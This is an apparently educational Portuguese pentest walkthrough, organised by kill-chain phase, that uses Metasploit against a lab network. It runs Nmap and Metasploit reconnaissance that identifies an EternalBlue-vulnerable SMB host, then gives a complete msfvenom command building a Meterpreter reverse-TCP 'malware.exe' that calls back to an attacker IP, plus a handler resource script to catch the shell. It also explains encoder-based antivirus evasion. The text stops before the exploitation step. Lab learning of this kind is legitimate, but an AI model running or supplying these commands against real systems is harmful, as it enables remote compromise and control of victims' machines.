# Cyber-Kill-Chain-com-Metasploit

# RECONHECIMENTO

Fase responsavel por reconhecer o ambiente, portas, vulnerabilidades

1. Criando BD Pentest para Armazenar os resultados 
```bash
workspace -a pentest
```

2. NMAP - Descobrindo todos os IPs da Rede 75 e armazenando no BD
```bash
db_nmap 192.168.75.0/24
hosts
```

![Recon](evidence/r1.png)

3. Descobrindo todos os hosts com os IPs no BD
```bash
use auxiliary/scanner/netbios/nbname
hosts -R
exploit
```

![Recon](evidence/r2.png)

4. Hosts descobertos
hosts

![Recon](evidence/r3.png)

Vamos utilizar a maquina 131

6. Descobrindo as portas e os serviços 
```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.75.131
exploit
```

![Recon](evidence/r4.png)

Comando mostra os serviços que estão nas maquinas
```bash
services
```

![Recon](evidence/r5.png)

Identificado as portas 130 e 445 do SMB.

Enumerando as vulnerabilidades de SMB da maquina
```bash
nmap --script smb-vuln* -p139,445 192.168.75.131
```
![Recon](evidence/r6.png)

Vamos explorar essa vulnerabilidade do Eternal Blue

Essa fase também é responsavel por identificar os mecanismos de defesa, e utilizar um encoder para evasão das defesas

Um encoder modifica o binário do script do Payload para fazer o by-pass do antivírus do alvo.


### 1. Scan de todas as portas

# ARMAMENTO

Após identificar as vulnerabilidades, nessa fase vamos realizar os exploits das vulnerabilidades reconhecidas.

O `msfvenom` gera um payload em vários formatos, como `.exe`, `.dll`, script etc.

É importante utilizar encoder para evasão das defesas, porém não vamos fazer nesse pentest.
Como não tem encoder, se for jogar em um VirusTotal, vai acusar.

**Criado um reverse TCP com o Meterpreter utilizando o `msfvenom`, chamado `malware.exe`.**

```bash
msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.75.130 lport=666 -f exe -o /home/kali/attack/malware.exe
```


![Arm](evidence/a1.png)



Criar um Resource Script com um payload do `Meterpreter`, permitindo iniciar o listener que vai ficar aguardando a conexão.

Meterpreter é um payload do Metasploit que permite estabelecer uma sessão interativa com o sistema remoto.

**Resource Script**

```bash
nano /usr/share/metasploit-framework/scripts/resource/eternal.rc
```

```text
use exploit/multi/handler
use payload/windows/meterpreter/reverse_tcp
set LHOST 192.168.75.130
set LPORT 666
exploit
```



